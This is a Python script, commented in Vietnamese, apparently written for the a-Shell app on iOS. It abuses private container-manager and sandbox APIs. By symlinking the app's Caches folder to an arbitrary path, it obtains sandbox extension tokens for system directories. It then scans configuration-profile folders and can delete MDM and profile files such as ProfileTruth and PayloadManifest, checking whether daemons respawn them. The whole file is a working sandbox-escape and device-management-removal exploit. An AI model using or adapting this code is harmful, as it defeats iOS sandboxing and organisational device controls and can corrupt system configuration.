#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# wqfiles_port.py (v2 full)
# Quét + test ghi/xóa + xóa target (stub/MCM/ProfileTruth/HoldingTank/...) + respawn check
import os, sys, ctypes, shutil, stat, plistlib, argparse, time

GROUP_ID = "group.AsheKube.a-Shell"
_APPNAME = None
CACHES = None
FLAGS = [("std", 0x0000008000000000), ("legacy", 0x0000008100000000)]
TRACE = False

ROOT = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles"
EXTRA_ROOTS = [
    "/private/var/mobile/Library/ConfigurationProfiles",
    "/private/var/mobile/Library/Managed Preferences",
    "/private/var/db/ConfigurationProfiles",
]

TARGET_EXACT = {
    "mcsettingsevents.plist",
    "payloadmanifest.plist",
    "payloaddependency.plist",
    "profiletruth.plist",
    "mcmeta.plist",
    "usersettings.plist",
    "namespacedusersettings.plist",
}
TARGET_PREFIX = (
    "holdingtankmanifest",
    "namespacedusersettings",
)
KEEP_CLOUD = "cloudconfigurationdetails.plist"


def p(*a):
    print(*a, flush=True)


_cm = _xpc = _sb = _libc = None


def _load():
    global _cm, _xpc, _sb, _libc
    if _cm is not None:
        return
    _cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    _xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    _sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    _libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")

    _cm.container_query_create.restype = ctypes.c_void_p
    _cm.container_query_create.argtypes = []
    _cm.container_query_set_class.restype = None
    _cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_set_group_identifiers.restype = None
    _cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    _cm.container_query_operation_set_part.restype = None
    _cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_operation_set_flags.restype = None
    _cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_get_single_result.restype = ctypes.c_void_p
    _cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    _cm.container_query_free.restype = None
    _cm.container_query_free.argtypes = [ctypes.c_void_p]
    _cm.container_copy_sandbox_token.restype = ctypes.c_void_p
    _cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    if hasattr(_cm, "container_copy_path"):
        _cm.container_copy_path.restype = ctypes.c_void_p
        _cm.container_copy_path.argtypes = [ctypes.c_void_p]

    _xpc.xpc_string_create.restype = ctypes.c_void_p
    _xpc.xpc_string_create.argtypes = [ctypes.c_char_p]

    _sb.sandbox_extension_consume.restype = ctypes.c_int64
    _sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
    _sb.sandbox_extension_release.restype = ctypes.c_int
    _sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

    _libc.free.restype = None
    _libc.free.argtypes = [ctypes.c_void_p]


def _copy_tok(r):
    ptr = _cm.container_copy_sandbox_token(r)
    if not ptr:
        return None
    try:
        return ctypes.string_at(ptr)
    finally:
        _libc.free(ptr)


def _copy_path(r):
    if not hasattr(_cm, "container_copy_path"):
        return None
    ptr = _cm.container_copy_path(r)
    if not ptr:
        return None
    try:
        return ctypes.string_at(ptr)
    finally:
        _libc.free(ptr)


def resolve_appname():
    global _APPNAME, CACHES
    if _APPNAME is not None:
        return _APPNAME
    _load()
    for fl in (0x0000008000000000, 0x0000008100000000, 0):
        q = _cm.container_query_create()
        if not q:
            continue
        ident = _xpc.xpc_string_create(GROUP_ID.encode())
        if not ident:
            _cm.container_query_free(q)
            continue
        try:
            _cm.container_query_set_class(q, 7)
            _cm.container_query_set_group_identifiers(q, ident)
            _cm.container_query_operation_set_part(q, 3)
            _cm.container_query_operation_set_flags(q, fl)
            r = _cm.container_query_get_single_result(q)
            if r:
                pth = _copy_path(r)
                if pth:
                    path = pth.decode()
                    if path.startswith("/var/"):
                        path = "/private" + path
                    _APPNAME = path
                    CACHES = f"{_APPNAME}/Library/Caches"
                    return _APPNAME
        finally:
            _cm.container_query_free(q)
    return None


def _cleanup():
    if not CACHES:
        return
    try:
        if os.path.islink(CACHES):
            os.unlink(CACHES)
    except OSError:
        pass


def grant(path):
    if resolve_appname() is None:
        return None
    _load()
    path = os.path.abspath(path)
    if path.startswith("/var/"):
        path = "/private" + path
    for name, fl in FLAGS:
        try:
            _cleanup()
            os.makedirs(os.path.dirname(CACHES), exist_ok=True)
            os.symlink(path, CACHES)
        except OSError:
            continue
        q = _cm.container_query_create()
        if not q:
            _cleanup()
            continue
        ident = _xpc.xpc_string_create(GROUP_ID.encode())
        if not ident:
            _cm.container_query_free(q)
            _cleanup()
            continue
        try:
            _cm.container_query_set_class(q, 7)
            _cm.container_query_set_group_identifiers(q, ident)
            _cm.container_query_operation_set_part(q, 3)
            _cm.container_query_operation_set_flags(q, fl)
            r = _cm.container_query_get_single_result(q)
            if not r:
                continue
            tok = _copy_tok(r)
            if not tok:
                continue
            h = _sb.sandbox_extension_consume(tok)
            if h < 0:
                continue
            try:
                fd = os.open(path, os.O_RDONLY)
                os.close(fd)
                return h
            except OSError:
                _sb.sandbox_extension_release(h)
                continue
        finally:
            _cm.container_query_free(q)
            _cleanup()
    return None


def release(h):
    if h and h >= 0:
        _sb.sandbox_extension_release(h)


def is_target(name, include_cloud=False):
    low = name.lower()
    if "stub" in low:
        return True
    if low in TARGET_EXACT:
        return True
    if any(low.startswith(pref) for pref in TARGET_PREFIX):
        return True
    if include_cloud and low == KEEP_CLOUD:
        return True
    return False


def scan_tree(path, depth, max_depth, files, stats):
    if depth > max_depth:
        return

    h = grant(path)
    if h is None:
        stats["errors"] += 1
        p(f"{'  '*depth}[!] grant fail: {path}")
        return

    subdirs = []
    try:
        try:
            entries = sorted(os.listdir(path))
        except OSError as e:
            stats["errors"] += 1
            p(f"{'  '*depth}[!] listdir fail {path}: {e}")
            return

        stats["dirs"] += 1
        ind = "  " * depth
        p(f"{ind}[{depth}] {os.path.basename(path)}/  ({len(entries)} items)")

        for name in entries:
            fp = os.path.join(path, name)
            try:
                st = os.lstat(fp)
            except OSError as e:
                stats["errors"] += 1
                ext = os.path.splitext(name)[1].lower()
                files.append({
                    "path": fp, "name": name, "ext": ext,
                    "size": -1, "uid": -1, "mode": "?",
                    "is_dir": False, "lstat_error": str(e),
                })
                p(f"{ind}  [LSTAT-FAIL] {name} ({e})")
                continue

            mode = st.st_mode
            ext = os.path.splitext(name)[1].lower()

            if stat.S_ISLNK(mode):
                target = ""
                try:
                    target = os.readlink(fp)
                except OSError:
                    pass
                files.append({
                    "path": fp, "name": name, "ext": ext,
                    "size": st.st_size, "uid": st.st_uid,
                    "mode": oct(mode & 0o7777),
                    "is_dir": False, "is_link": True,
                    "link_target": target,
                })
                p(f"{ind}  [LINK] {name} -> {target} (uid={st.st_uid})")

            elif stat.S_ISDIR(mode):
                if "stub" in name.lower():
                    stats["stubs"] += 1
                    files.append({
                        "path": fp, "name": name, "ext": ".stub_dir",
                        "size": 0, "uid": st.st_uid,
                        "mode": oct(mode & 0o7777),
                        "is_dir": True,
                    })
                    p(f"{ind}  [DIR-STUB] {name}/  (uid={st.st_uid})")
                subdirs.append(fp)

            elif stat.S_ISREG(mode):
                stats["files"] += 1
                if ext == ".stub" or "stub" in name.lower():
                    stats["stubs"] += 1
                files.append({
                    "path": fp, "name": name, "ext": ext,
                    "size": st.st_size, "uid": st.st_uid,
                    "mode": oct(mode & 0o7777),
                    "is_dir": False,
                })
                flag = " ← STUB!" if (ext == ".stub" or "stub" in name.lower()) else ""
                p(f"{ind}  {name}  ({st.st_size} B, uid={st.st_uid}){flag}")

            else:
                files.append({
                    "path": fp, "name": name, "ext": ext,
                    "size": st.st_size, "uid": st.st_uid,
                    "mode": oct(mode & 0o7777),
                    "is_dir": False, "is_other": True,
                })
                p(f"{ind}  [OTHER] {name} mode={oct(mode & 0o7777)}")
    finally:
        release(h)

    # Đệ quy sau khi release để không đè symlink CACHES của grant cha
    for sd in subdirs:
        scan_tree(sd, depth + 1, max_depth, files, stats)


def delete_path(entry):
    path = entry["path"]
    is_dir = entry.get("is_dir", False) or os.path.isdir(path)
    parent = os.path.dirname(path)
    h = grant(parent)
    if h is None:
        return False, "no_grant"
    try:
        if not os.path.exists(path):
            return True, "already_gone"
        if is_dir and not os.path.islink(path):
            shutil.rmtree(path)
        else:
            os.unlink(path)
        return True, "deleted"
    except PermissionError as e:
        return False, f"EPERM errno={e.errno}"
    except OSError as e:
        return False, f"OSError: {e}"
    finally:
        release(h)


def check_exists(path):
    parent = os.path.dirname(path)
    h = grant(parent)
    if h is None:
        return None
    try:
        return os.path.exists(path)
    finally:
        release(h)


def test_write_delete(dirpath, filename):
    tmp = os.path.join(dirpath, f".wq_test_{os.getpid()}_{filename}")
    results = {}
    try:
        with open(tmp, "wb") as f:
            f.write(b"wqfiles_port test write\n")
        results["write"] = "OK"
    except PermissionError as e:
        results["write"] = f"DENIED errno={e.errno}"
        return results
    except OSError as e:
        results["write"] = f"ERR {e}"
        return results

    try:
        with open(tmp, "rb") as f:
            data = f.read()
        results["read_back"] = f"OK ({len(data)} B)"
    except OSError as e:
        results["read_back"] = f"ERR {e}"

    try:
        os.unlink(tmp)
        results["delete"] = "OK"
    except PermissionError as e:
        results["delete"] = f"DENIED errno={e.errno}"
        try:
            os.unlink(tmp)
        except Exception:
            pass
    except OSError as e:
        results["delete"] = f"ERR {e}"
    return results


def test_modify_existing(path):
    results = {}
    h = grant(os.path.dirname(path))
    if h is None:
        return {"error": "no grant"}
    try:
        try:
            with open(path, "rb") as f:
                data = f.read()
            results["read"] = f"OK {len(data)} B"
        except Exception as e:
            results["read"] = f"ERR {e}"
            return results

        tmp = path + f".wq_test_{os.getpid()}"
        try:
            with open(tmp, "wb") as f:
                f.write(data)
            results["write_new_file"] = "OK"
            os.unlink(tmp)
            results["delete_new_file"] = "OK"
        except PermissionError as e:
            results["write_new_file"] = f"DENIED errno={e.errno}"
        except OSError as e:
            results["write_new_file"] = f"ERR {e}"

        try:
            fd = os.open(path, os.O_RDWR)
            os.close(fd)
            results["open_rdwr"] = "OK (có thể sửa file này)"
        except PermissionError as e:
            results["open_rdwr"] = f"DENIED errno={e.errno}"
        except OSError as e:
            results["open_rdwr"] = f"ERR {e}"
    finally:
        release(h)
    return results


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--test-write", action="store_true")
    ap.add_argument("--test-modify", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--delete", action="store_true")
    ap.add_argument("--include-cloud", action="store_true")
    ap.add_argument("--wait", type=int, default=2)
    ap.add_argument("--max-depth", type=int, default=6)
    ap.add_argument("--no-extra-roots", action="store_true")
    args = ap.parse_args()

    p("=== wqfiles_port.py v2 (full) ===")
    p(f"uid={os.getuid()} pid={os.getpid()}")
    p(f"root: {ROOT}")
    p(f"AppGroup: {resolve_appname()}")
    p(f"CACHES: {CACHES}\n")

    roots = [ROOT]
    if not args.no_extra_roots:
        roots.extend(EXTRA_ROOTS)

    files = []
    stats = {"dirs": 0, "files": 0, "stubs": 0, "errors": 0}

    for r in roots:
        p(f"{'='*70}")
        p(f"QUÉT CÂY: {r}")
        p(f"{'='*70}")
        scan_tree(r, 0, args.max_depth, files, stats)

    p(f"\nStats: {stats['dirs']} dirs, {stats['files']} files, "
      f"{stats['stubs']} stubs, {stats['errors']} errors")

    p(f"\n{'='*70}")
    p(f"TẤT CẢ FILE ({len(files)})")
    p(f"{'='*70}")
    for f in sorted(files, key=lambda x: x["path"]):
        kind = "DIR" if f.get("is_dir") else (
            "LINK" if f.get("is_link") else f.get("ext", "?")
        )
        if f.get("lstat_error"):
            kind = "LSTAT-ERR"
        elif f.get("is_other"):
            kind = "OTHER"
        p(f"  {kind:10} {f.get('size', -1):>9} B  uid={f.get('uid', -1)}  {f['path']}")

    targets = [f for f in files if is_target(f["name"], args.include_cloud)]
    p(f"\n{'='*70}")
    p(f"TARGET SẼ XỬ LÝ ({len(targets)})")
    p(f"{'='*70}")
    for t in targets:
        kind = "DIR" if t.get("is_dir") else (
            "LINK" if t.get("is_link") else "FILE"
        )
        p(f"  [{kind}] {t['path']}")

    if args.dry_run or not args.delete:
        p("\n[*] Chưa xóa (dùng --delete để xóa thật).")
    else:
        p(f"\n{'='*70}")
        p("XÓA TARGET")
        p(f"{'='*70}")
        deleted, failed = [], []
        for t in targets:
            ok, reason = delete_path(t)
            ex = check_exists(t["path"])
            p(f"  [{'OK' if ok else 'FAIL'}] {t['path']} — {reason}, exists_after={ex}")
            if ok and ex is False:
                deleted.append(t)
            else:
                failed.append((t, reason, ex))

        if args.wait > 0:
            p(f"\n[*] Chờ {args.wait}s kiểm tra daemon tái tạo...")
            time.sleep(args.wait)

        p(f"\n{'='*70}")
        p("RESPAWN CHECK")
        p(f"{'='*70}")
        respawned = []
        for t in deleted:
            ex = check_exists(t["path"])
            if ex:
                p(f"  [RESPAWNED] {t['path']}")
                respawned.append(t)
            else:
                p(f"  [GONE OK]   {t['path']}")

        p(f"\n{'='*70}")
        p("TỔNG KẾT XÓA")
        p(f"{'='*70}")
        p(f"  Targets   : {len(targets)}")
        p(f"  Deleted   : {len(deleted)}")
        p(f"  Failed    : {len(failed)}")
        p(f"  Respawned : {len(respawned)}")
        if failed:
            p("\n[!] Lỗi:")
            for t, reason, ex in failed:
                p(f"    - {t['path']} ({reason}, exists={ex})")
        if respawned:
            p("\n[!] Bị daemon tái tạo ngay:")
            for t in respawned:
                p(f"    - {t['path']}")

    if args.test_write:
        p(f"\n{'='*70}")
        p("TEST GHI + XÓA FILE TẠM")
        p(f"{'='*70}")
        test_dirs = [ROOT]
        for f in files:
            d = os.path.dirname(f["path"])
            if d not in test_dirs:
                test_dirs.append(d)
        for d in test_dirs:
            res = test_write_delete(d, "test")
            p(f"\n  [{d}]")
            for k, v in res.items():
                p(f"    {k}: {v}")

    if args.test_modify:
        p(f"\n{'='*70}")
        p("TEST OPEN O_RDWR TRÊN CÁC FILE PLIST")
        p(f"{'='*70}")
        plist_files = [f for f in files if f.get("ext") == ".plist"]
        for f in sorted(plist_files, key=lambda x: -x.get("size", 0))[:10]:
            res = test_modify_existing(f["path"])
            p(f"\n  [{f.get('size')} B] {f['path']}")
            for k, v in res.items():
                p(f"    {k}: {v}")

    p("\n=== done ===")


if __name__ == "__main__":
    main()
